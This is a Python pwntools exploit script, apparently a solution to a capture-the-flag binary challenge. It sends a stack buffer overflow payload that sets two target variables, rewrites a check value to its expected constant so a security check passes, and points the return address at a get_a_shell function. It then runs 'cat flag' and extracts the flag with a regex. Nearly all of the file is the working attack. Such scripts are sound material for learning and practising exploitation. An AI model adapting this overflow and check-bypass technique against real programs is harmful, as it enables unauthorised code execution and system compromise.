#!/usr/bin/env python

import sys, re
from pwn import *


if len(sys.argv) == 2:
    prog = sys.argv[1]
else:
    prog=os.path.basename(os.getcwd())

context.terminal = ["tmux", "splitw", "-h"]

e = ELF(prog)
p = process(prog)

# exploit the program!

# First 20 bytes of padding to reach the target variables,
# then p32(0x44434241): ABCD,
# then p32(0x48474645): EFGH,
# followed by more padding for the stack frame gaps,
# then p32(0x0804876b): overwrites 'new_return_address' with its original
# expected value to bypass the security check.
# The rest is just more padding to reach the actual return address of the caller.
# and finally the shell address for the overwrite.

addr_get_a_shell = p32(e.symbols['get_a_shell'])

buf = p.recvline()

p.sendline(20 * b"A" + p32(0x44434241) + p32(0x48474645) + b"AAAA" + b"BBBB" + p32(0x0804876b) + b"K" * 0x18 + b"CCCC" + addr_get_a_shell)

# get the flag
# p.interactive()
sleep(0.5)
p.sendline(b"cat flag")
flag = re.search(br'candl\{[ -z|~]*}', p.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag)
